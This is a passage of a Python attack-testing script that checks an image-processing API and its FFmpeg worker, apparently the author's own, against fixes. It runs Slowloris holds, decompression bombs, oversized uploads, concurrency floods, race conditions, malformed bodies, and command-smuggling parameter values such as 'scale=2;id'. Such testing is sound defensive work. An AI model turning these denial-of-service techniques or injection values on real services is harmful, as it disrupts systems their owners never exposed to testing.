def attack_19():
    res = Result(19, "Malformed bodies crash the handler",
                 f"{WORKER}/run with bad JSON types / invalid UTF-8")
    total, dropped = 0.0, 0
    cases = [("args=[1]", None, {"args": [1]}),
             ("args='abc'", None, {"args": "abc"}),
             ("invalid UTF-8", b"\xff\xfe{", None)]
    for label, raw, payload in cases:
        s, t, r = worker_post("/run", payload=payload, raw=raw, timeout=15)
        total += t
        no_response = r is None
        dropped += no_response
        res.add(f"{label}: {s}"
                + (" (connection dropped, no HTTP response)" if no_response
                   else f", body {snip(r.text, 80)}"))
    alive = http_health(WORKER) is not None
    res.add(f"worker still answers /health afterwards: {alive} "
            "(exceptions are logged in docker compose logs ffmpeg)")
    res.status, res.seconds = f"{dropped}/3 dropped", total
    res.verdict = "WORKED" if dropped else "BLOCKED"
    report(res)


def attack_20():
    res = Result(20, "Slowloris on the worker (hold 30 s)",
                 f"{WORKER} raw socket, Content-Length larger than the body")
    sock = socket.create_connection(("ffmpeg", 8080), timeout=5)
    sock.sendall(b"POST /run HTTP/1.1\r\nHost: ffmpeg\r\n"
                 b"Content-Type: application/json\r\nContent-Length: 1000\r\n\r\n{")
    start = time.monotonic()
    time.sleep(3)
    direct = http_health(WORKER, timeout=3)
    res.add(f"worker /health during hold: "
            f"{'timed out (3s)' if direct is None else f'{direct:.2f}s'}")
    fallback, battle_status = _fallback_check(res, "during hold")
    remaining = 30 - (time.monotonic() - start)
    if remaining > 0:
        time.sleep(remaining)
    res.add(f"at {time.monotonic() - start:.0f}s: {states_text()}")
    sock.close()
    res.seconds = time.monotonic() - start
    res.status = "held 30s"
    res.add(wait_healthy("attack 20"))
    res.verdict = ("WORKED" if direct is None and (fallback or battle_status == 503)
                   else "BLOCKED")
    report(res)


# ============================================================
# Phase 3: extreme parameters
# ============================================================

def attack_8():
    res = Result(8, "Image smaller than 8x8", "POST /jpeg/encode")
    status, secs, r = api_upload("/jpeg/encode", png_bytes(small_image(8, 7, 7)), "t.png")
    res.status, res.seconds = status, secs
    res.add(f"7x7 PNG -> body: {snip(r.text if r is not None else '')}")
    s2, _, r2 = api_upload("/image/resize", png_bytes(small_image(8, 1, 1)), "t.png",
                           params={"scale": 2})
    res.add(f"control: 1x1 PNG on /image/resize scale=2 -> HTTP {s2} "
            f"{snip(r2.text if r2 is not None else '', 80)}")
    res.verdict = "WORKED" if status == 500 else "BLOCKED"
    report(res)


def attack_21():
    res = Result(21, "Extreme scale values", "POST /image/resize?scale=...")
    data = png_bytes(small_image(21))
    codes, total = [], 0.0
    for value in ("0", "-1", "99999", str(10 ** 20), "2;id"):
        status, secs, r = api_upload("/image/resize", data, "s.png",
                                     params={"scale": value})
        total += secs
        codes.append(status)
        res.add(f"scale={value}: HTTP {status} {snip(r.text if r is not None else '', 70)}")
    res.status, res.seconds = "/".join(map(str, codes)), total
    res.verdict = ("BLOCKED" if all(isinstance(c, int) and 400 <= c < 500 for c in codes)
                   else "WORKED")
    report(res)


def attack_22():
    res = Result(22, "Extreme target_size_bytes", "POST /battle?target_size_bytes=...")
    data = png_bytes(small_image(22))
    total, findings = 0.0, []
    for value in ("0", "-5", "1e12", "1000000000000", "1"):
        status, secs, r = api_upload("/battle", data, "b.png",
                                     params={"target_size_bytes": value}, timeout=120)
        total += secs
        body = r.text if r is not None else ""
        if value == "1":
            RECORDED_BODIES[22] = body
        findings.append((value, status))
        res.add(f"target={value}: HTTP {status} in {secs:.1f}s: {snip(body, 140)}")
    res.status = "/".join(str(s) for _, s in findings)
    res.seconds = total
    bad = [v for v, s in findings if s == 500 or (v in ("0", "-5") and s == 200)]
    res.verdict = "WORKED" if bad else "BLOCKED"
    if bad:
        res.add(f"values that broke it: {bad}")
    report(res)


def attack_23():
    res = Result(23, "Invalid chroma mode", "POST /image/chroma and worker /chroma")
    data = png_bytes(small_image(23))
    codes, total = [], 0.0
    for value in ("4:1:1", "4:2:0;x"):
        status, secs, r = api_upload("/image/chroma", data, "c.png",
                                     params={"subsampling": value})
        total += secs
        codes.append(status)
        res.add(f"API subsampling={value!r}: HTTP {status}")
    data_put(PREFIX + "in.png", png_bytes(np.zeros((240, 320, 3), np.uint8)))
    s, t, r = worker_post("/chroma", {"input_file": PREFIX + "in.png",
                                      "output_file": PREFIX + "bogus.png",
                                      "subsampling": "bogus"})
    total += t
    ok = r is not None and r.ok and r.json().get("success") is True
    res.add(f"worker subsampling='bogus': HTTP {s}, success={ok} "
            + ("(silently treated as 4:2:0)" if ok else "(rejected)"))
    res.status, res.seconds = "/".join(map(str, codes + [s])), total
    api_blocked = all(c == 422 for c in codes)
    res.verdict = "PARTIAL" if api_blocked and ok else ("BLOCKED" if api_blocked else "WORKED")
    report(res)


def attack_28():
    res = Result(28, "Information disclosure in error messages",
                 "bodies recorded in attacks 5, 10, 22")
    markers = ["/data/", "/etc/", "ffmpeg", "Invalid data", "cannot identify",
               "image file is truncated", "Errno", "stderr", "command"]
    leaks = 0
    for attack_id, body in sorted(RECORDED_BODIES.items()):
        found = [m for m in markers if m in (body or "")]
        leaks += bool(found)
        res.add(f"attack {attack_id}: internal details {found or 'none'}")
    res.status, res.verdict = "analysis", "WORKED" if leaks else "BLOCKED"
    report(res)


# ============================================================
# Phase 4: API denial of service (heaviest last)
# ============================================================

def battle_race_child():
    """Runs as UID 1000 in a child process: concurrent FFmpegClient.battle().

    This simulates several API workers/replicas sharing the /data volume (what
    `uvicorn --workers N`, or turning the async endpoints into plain `def`,
    would do). Prints a JSON summary on stdout.
    """
    from services.ffmpeg_client import FFmpegClient
    ramp = np.tile(np.linspace(0, 255, 128).astype(np.uint8), (128, 1))
    images = {
        "gradient": np.dstack([ramp, ramp.T, np.full_like(ramp, 128)]),
        "noise": np.random.default_rng(0).integers(0, 256, (128, 128, 3),
                                                   dtype=np.uint8),
    }
    client = FFmpegClient()
    target = 3000
    refs = {name: client.battle(img, target) for name, img in images.items()}

    def one(name):
        try:
            return name, client.battle(images[name], target), None
        except Exception as exc:  # noqa: BLE001 - we want every failure type
            return name, None, f"{type(exc).__name__}: {str(exc)[:120]}"

    jobs = ["gradient", "noise"] * 4
    with cf.ThreadPoolExecutor(max_workers=8) as pool:
        runs = list(pool.map(one, jobs))
    print(json.dumps({"refs": refs, "runs": runs}))


def _same_battle(a, b):
    keys = (("jpeg", "size_bytes"), ("jpeg", "psnr"), ("jpeg2000", "size_bytes"))
    return all(a[x][y] == b[x][y] for x, y in keys)


def attack_27():
    res = Result(27, "Concurrent battles race on /data (baseline glob + global cleanup)",
                 "FFmpegClient.battle x8 in parallel (child process, UID 1000) + "
                 "4 parallel POST /battle")
    start = time.monotonic()
    kwargs = {}
    if hasattr(os, "geteuid") and os.geteuid() == 0:
        kwargs = {"user": 1000, "group": 1000, "extra_groups": []}
    env = dict(os.environ, FFMPEG_SERVICE_URL=WORKER, SHARED_DATA_DIR=DATA_DIR)
    proc = subprocess.run([sys.executable, os.path.abspath(__file__),
                           "--battle-race-child"], capture_output=True, text=True,
                          timeout=600, env=env, cwd="/tmp", **kwargs)
    res.seconds = time.monotonic() - start
    if proc.returncode != 0:
        res.status, res.verdict = "child failed", "PARTIAL"
        res.add(f"child stderr: {snip(proc.stderr, 300)}")
        report(res)
        return
    data = json.loads(proc.stdout.strip().splitlines()[-1])
    refs, runs = data["refs"], data["runs"]
    wrong = [n for n, r, e in runs if r is not None and not _same_battle(r, refs[n])]
    errors = [e for _, _, e in runs if e]
    res.status = f"{8 - len(wrong) - len(errors)}/8 correct"
    res.add("sequential reference: gradient JPEG "
            f"{refs['gradient']['jpeg']['size_bytes']} B / PSNR "
            f"{refs['gradient']['jpeg']['psnr']}, noise JPEG "
            f"{refs['noise']['jpeg']['size_bytes']} B / PSNR {refs['noise']['jpeg']['psnr']}")
    res.add(f"parallel: {len(wrong)} results differ from the reference "
            f"(computed on the wrong image), {len(errors)} crashed")
    for err in errors[:3]:
        res.add(f"  error: {snip(err, 150)}")
    for n, r, e in runs:
        if r is not None and not _same_battle(r, refs[n]):
            res.add(f"  {n}: got JPEG {r['jpeg']['size_bytes']} B / PSNR "
                    f"{r['jpeg']['psnr']} (expected {refs[n]['jpeg']['size_bytes']} B)")
            break
    # Same thing through the real API: the single event loop serialises it.
    ramp = np.tile(np.linspace(0, 255, 128).astype(np.uint8), (128, 1))
    grad_png = png_bytes(np.dstack([ramp, ramp.T, np.full_like(ramp, 128)]))
    noise_png = png_bytes(np.random.default_rng(0).integers(0, 256, (128, 128, 3),
                                                            dtype=np.uint8))
    t0 = time.monotonic()
    with cf.ThreadPoolExecutor(max_workers=4) as pool:
        futures = [(n, pool.submit(api_upload, "/battle", png, "b.png",
                                   {"target_size_bytes": 3000}, 180))
                   for n, png in (("gradient", grad_png), ("noise", noise_png)) * 2]
        api_runs = [(n, f.result()) for n, f in futures]
    consistent = sum(1 for n, (s, _, r) in api_runs
                     if s == 200 and _same_battle(r.json(), refs[n]))
    res.add(f"through the API (4 parallel POST /battle): {consistent}/4 correct in "
            f"{time.monotonic() - t0:.1f}s (before the fixes the async endpoint ran "
            "them one at a time, which hid the race)")
    leftovers = data_files()
    res.add(f"/data files left after the race: {len(leftovers)}")
    res.verdict = "WORKED" if wrong or errors else "BLOCKED"
    report(res)
    data_cleanup()


def attack_1():
    res = Result(1, "200 MB upload (no size limit)", "POST /jpeg/encode")
    path = os.path.join(TMP, "big.png")
    with open(path, "wb") as fh:
        for _ in range(200):
            fh.write(os.urandom(2**20))
    mem = MemoryMonitor(API_CONTAINER)
    health = HealthMonitor()
    mem.start()
    health.start()
    with open(path, "rb") as fh:
        status, secs, r = api_upload("/jpeg/encode", fh, "big.png", timeout=180)
    time.sleep(1)
    health.stop()
    mem.stop()
    os.remove(path)
    res.status, res.seconds = status, secs
    res.add(("200 MB of random bytes accepted and read" if status != 413
             else "200 MB upload refused with 413") + "; body: "
            f"{snip(r.text if r is not None else '', 120)}")
    res.add(mem.text())
    res.add(health.summary())
    res.add(wait_healthy("attack 1"))
    res.verdict = ("WORKED" if status != 413 and mem.delta_mb() > 150
                   else "PARTIAL" if status != 413 else "BLOCKED")
    report(res)


def attack_24():
    res = Result(24, "1,000,000 pixels in one JSON body", "POST /color/rgb-to-yuv")
    # 1,000,000 pixels is the original attack (~26 MB). After the upload limit
    # (group E) that alone is refused by the general 21 MB body limit, so the
    # list-size fix (group F) is checked with bodies that pass it: 700,000
    # pixels (~18 MB) and 10,001 pixels (one over the per-request maximum).
    statuses, worst_delta, loop_blocked, total = [], 0.0, False, 0.0
    for count in (1_000_000, 700_000, 10_001):
        body = json.dumps({"pixels": [{"r": 1, "g": 2, "b": 3}] * count}).encode()
        mem = MemoryMonitor(API_CONTAINER)
        health = HealthMonitor()
        mem.start()
        health.start()
        start = time.monotonic()
        try:
            r = requests.post(f"{API}/color/rgb-to-yuv", data=body, timeout=180,
                              headers={"Content-Type": "application/json"})
            status, size = r.status_code, len(r.content)
        except requests.RequestException as exc:
            status, size = type(exc).__name__, 0
        secs = time.monotonic() - start
        total += secs
        time.sleep(1)
        health.stop()
        mem.stop()
        statuses.append(status)
        worst_delta = max(worst_delta, mem.delta_mb())
        loop_blocked = loop_blocked or health.worst("api") > 2
        res.add(f"{count:,} pixels: request body {len(body) / 2**20:.1f} MB -> HTTP {status} "
                f"in {secs:.1f}s, response {size / 2**20:.1f} MB")
        res.add(f"  {mem.text()}")
        res.add(f"  {health.summary()}")
        res.add(f"  {wait_healthy('attack 24')}")
    res.status, res.seconds = "/".join(map(str, statuses)), total
    refused = all(s in (413, 422) for s in statuses)
    res.verdict = ("WORKED" if loop_blocked or worst_delta > 500
                   else "BLOCKED" if refused else "PARTIAL")
    report(res)


def attack_25():
    res = Result(25, "100 concurrent /jpeg/encode (event loop blocked), 60 s cap",
                 "POST /jpeg/encode x100")
    data = png_bytes(small_image(25))
    health = HealthMonitor()
    health.start()
    start = time.monotonic()
    pool = cf.ThreadPoolExecutor(max_workers=100)
    futures = [pool.submit(api_upload, "/jpeg/encode", data, "j.png", None, 60)
               for _ in range(100)]
    done, _ = cf.wait(futures, timeout=62)
    res.seconds = time.monotonic() - start
    health.stop()
    states = states_text()
    pool.shutdown(wait=False, cancel_futures=True)
    completed = sum(1 for f in done if f.result()[0] == 200)
    res.status = f"{completed}/100 answered within 60s"
    res.add("each request alone takes ~0.6 s (308 blocks x 2.1 ms)")
    res.add(health.summary())
    res.add(f"at the end of the window: {states}")
    res.add(wait_healthy("attack 25"))
    res.verdict = "WORKED" if health.worst("api") > 2 else "BLOCKED"
    report(res)


def attack_4():
    res = Result(4, "One large photo on /jpeg/encode (CPU in async def), 60 s cap",
                 "POST /jpeg/encode with a 2400x1500 JPEG")
    data = jpeg_bytes(small_image(4, 1500, 2400))
    health = HealthMonitor()
    health.start()
    status, secs, _ = api_upload("/jpeg/encode", data, "big.jpg", timeout=60)
    health.stop()
    res.status, res.seconds = status, secs
    res.add(f"upload {len(data) / 2**20:.1f} MB, 56250 blocks x 2.1 ms = ~2 min of "
            "pure-Python DCT on the event loop")
    res.add(health.summary())
    res.add(f"at the end of the window: {states_text()}")
    res.add(wait_healthy("attack 4", restart_after=120))
    res.verdict = "WORKED" if health.worst("api") > 2 else "BLOCKED"
    report(res)


def attack_3():
    res = Result(3, "Just-under-limit decompression bomb (sized to the VM)",
                 "POST /image/resize, /battle, /jpeg/encode")
    info = docker("GET", "/info")
    if not info:
        res.status, res.verdict = "skipped", "PARTIAL"
        res.add("skipped: needs the docker socket to watch memory safely")
        report(res)
        return
    vm = info["MemTotal"]
    side = int(math.sqrt(BOMB_TARGET_FRACTION * vm / BYTES_PER_PIXEL_JPEG_PATH))
    side = min(side, 13000)
    res.add(f"Docker VM memory {vm / 2**30:.2f} GiB -> bomb {side}x{side} "
            f"({side * side / 1e6:.0f} Mpx, under Pillow's "
            f"{PILLOW_BOMB_ERROR_PIXELS / 1e6:.0f} Mpx error limit)")
    res.add(f"the planned 13000x13000 would need ~{13000 ** 2 * BYTES_PER_PIXEL_JPEG_PATH / 2**30:.0f} "
            f"GiB on /jpeg/encode: more than the whole VM, so it was NOT sent")
    # After the fixes: is a bomb just OVER the API's pixel limit refused before
    # it is decoded? (header-only PNG, so it costs nothing if it is refused)
    over_side = math.isqrt(API_MAX_IMAGE_PIXELS) + 1
    over = png_header_only(over_side, over_side)
    over_status, over_secs, over_r = api_upload("/image/resize", over, "over.png",
                                                params={"scale": 2}, timeout=30)
    # refused by the size check, not just "Invalid image" for the truncated data
    over_refused = (over_status in (400, 413) and over_r is not None
                    and "too large" in over_r.text.lower())
    res.add(f"{over_side}x{over_side} ({over_side ** 2 / 1e6:.2f} Mpx, just over "
            f"{API_MAX_IMAGE_PIXELS / 1e6:.0f} Mpx) on /image/resize: HTTP {over_status} in "
            f"{over_secs:.1f}s {snip(over_r.text if over_r is not None else '', 100)}")
    if side * side > API_MAX_IMAGE_PIXELS and over_refused:
        side = math.isqrt(API_MAX_IMAGE_PIXELS)
        res.add(f"bomb resized to {side}x{side}, just under the API limit")
    path = os.path.join(TMP, "bomb.png")
    size = png_solid_streamed(path, side)
    with open(path, "rb") as fh:
        bomb = fh.read()
    res.add(f"bomb file: {side}x{side} PNG, {size / 1024:.0f} KB")

    worst_delta, statuses, total = 0.0, [], over_secs
    for endpoint, params in (("/image/resize", {"scale": 2}),
                             ("/battle", {"target_size_bytes": 50000}),
                             ("/jpeg/encode", {"quality_factor": 50})):
        mem = MemoryMonitor(API_CONTAINER, abort_bytes=int(MEMORY_ABORT_FRACTION * vm))
        health = HealthMonitor()
        mem.start()
        health.start()
        status, secs, _ = api_upload(endpoint, bomb, "bomb.png", params=params, timeout=60)
        time.sleep(2)
        health.stop()
        mem.stop()
        total += secs
        statuses.append(status)
        worst_delta = max(worst_delta, mem.delta_mb())
        res.add(f"{endpoint}: {status} after {secs:.1f}s; {mem.text()}; "
                f"amplification x{mem.delta_mb() * 2**20 / size:,.0f}")
        res.add(f"  {health.summary()}")
        res.add(f"  {states_text()}")
        res.add(f"  {wait_healthy(f'attack 3 {endpoint}', restart_after=20)}")
        if mem.aborted:
            res.add("  stopped here: memory reached the safety limit")
            break
    os.remove(path)
    res.status, res.seconds = "/".join(map(str, [over_status] + statuses)), total
    # BLOCKED: over-limit images are refused and an image just under the
    # limit costs less than 1 GB on every endpoint
    res.verdict = ("WORKED" if worst_delta > 1000
                   else "BLOCKED" if over_refused else "PARTIAL")
    report(res)


# ============================================================
# Phase 5: notes only
# ============================================================

def notes_only():
    report(Result(31, "shell=True in ColorTranslator.resize / ffmpeg_metric",
                  "services/color.py, services/dwt.py",
                  status="note only", verdict="NOTE ONLY",
                  evidence=["latent command injection; no API route calls these "
                            "functions (only the legacy s1_scripts), so not "
                            "reachable from the network"]))
    report(Result(32, "Malicious media aimed at ffmpeg decoder bugs",
                  "ffmpeg 5.1 in the worker",
                  status="note only", verdict="NOTE ONLY",
                  evidence=["through the API, uploads are decoded by Pillow and "
                            "re-encoded to PNG before ffmpeg sees them; /run "
                            "(attack 13) bypasses that"]))


# ============================================================
# Main
# ============================================================

PHASES = [
    ("Phase 1: controls and configuration",
     [attack_30, attack_29, attack_2, attack_5, attack_6, attack_7, attack_9, attack_26]),
    ("Phase 2: FFmpeg worker attacks (10-20)",
     [attack_10, attack_11, attack_12, attack_13, attack_14, attack_15,
      attack_16, attack_17, attack_18, attack_19, attack_20]),
    ("Phase 3: extreme parameters",
     [attack_8, attack_21, attack_22, attack_23, attack_28]),
    ("Phase 4: API denial of service (heaviest last)",
     [attack_27, attack_1, attack_24, attack_25, attack_4, attack_3]),
    ("Phase 5: notes only", [notes_only]),
]
HEAVY = {attack_16, attack_17, attack_18, attack_20, attack_27, attack_1,
         attack_24, attack_25, attack_4, attack_3}
TMP = tempfile.mkdtemp(prefix="ex10_attacks_")


def cleanup():
    """Leave /data empty and remove the files attacks created in the worker."""
    removed = data_cleanup()
    tmp_rc = docker_exec(WORKER_CONTAINER, ["sh", "-c", "rm -f /tmp/ex10_*"])
    return removed, tmp_rc


def print_summary():
    out("\n" + "=" * 100)
    out("SUMMARY")
    out("=" * 100)
    out(f"{'#':>3} | {'attack':<58} | {'status':<22} | {'time':>7} | verdict")
    out("-" * 100)
    for res in sorted(RESULTS, key=lambda r: r.id):
        out(f"{res.id:>3} | {res.name[:58]:<58} | {str(res.status)[:22]:<22} | "
            f"{res.seconds:>6.1f}s | {res.verdict}")
    counts = {}
    for res in RESULTS:
        counts[res.verdict] = counts.get(res.verdict, 0) + 1
    out("-" * 100)
    out("totals: " + ", ".join(f"{k}={v}" for k, v in sorted(counts.items())))


def main():
    global out
    parser = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    parser.add_argument("--out", help="also write the report to this file (UTF-8)")
    parser.add_argument("--only", help="comma-separated attack ids, e.g. 13,15")
    parser.add_argument("--battle-race-child", action="store_true",
                        help=argparse.SUPPRESS)
    args = parser.parse_args()
    if args.battle_race_child:
        battle_race_child()
        return
    out = Tee(args.out)
    only = {int(x) for x in args.only.split(",")} if args.only else None

    out("Exercise 10: attack run")
    out(f"started   : {time.strftime('%Y-%m-%d %H:%M:%S %Z')}")
    out(f"targets   : {API} and {WORKER}")
    out(f"docker    : {'socket available' if docker_available() else 'NOT available'}")
    out(f"/data     : {'mounted' if os.path.isdir(DATA_DIR) else 'NOT mounted'}")
    info = docker("GET", "/info")
    if info:
        out(f"Docker VM : {info['MemTotal'] / 2**30:.2f} GiB RAM, {info['NCPU']} CPUs")
    out(f"before    : {states_text()}")
    out(wait_healthy("start"))
    if not docker_available():
        out("WARNING: heavy attacks are skipped without the docker socket.")

    for title, attacks in PHASES:
        out("\n" + "#" * 100 + f"\n# {title}\n" + "#" * 100)
        for attack in attacks:
            attack_id = int(attack.__name__.split("_")[1]) if attack is not notes_only else 31
            if only and attack_id not in only and not (attack is notes_only and
                                                       only & {31, 32}):
                continue
            if attack in HEAVY and not docker_available():
                out(f"\n[{attack_id:>2}] skipped (heavy, needs docker socket)")
                continue
            try:
                attack()
            except Exception as exc:  # noqa: BLE001 - one attack must not stop the run
                res = Result(attack_id, attack.__name__, "-", status="script error",
                             verdict="ERROR", evidence=[f"{type(exc).__name__}: {exc}"])
                report(res)
                out(wait_healthy(f"error in {attack.__name__}"))

    removed, tmp_rc = cleanup()
    out("\n" + "#" * 100)
    out(f"cleanup   : removed {removed} file(s) from /data; worker /tmp cleanup "
        f"exit code {tmp_rc}; /data now has {len(data_files())} file(s)")
    out(f"after     : {states_text()}")
    out(wait_healthy("the run"))
    print_summary()
    out(f"finished  : {time.strftime('%Y-%m-%d %H:%M:%S %Z')}")


if __name__ == "__main__":
    main()
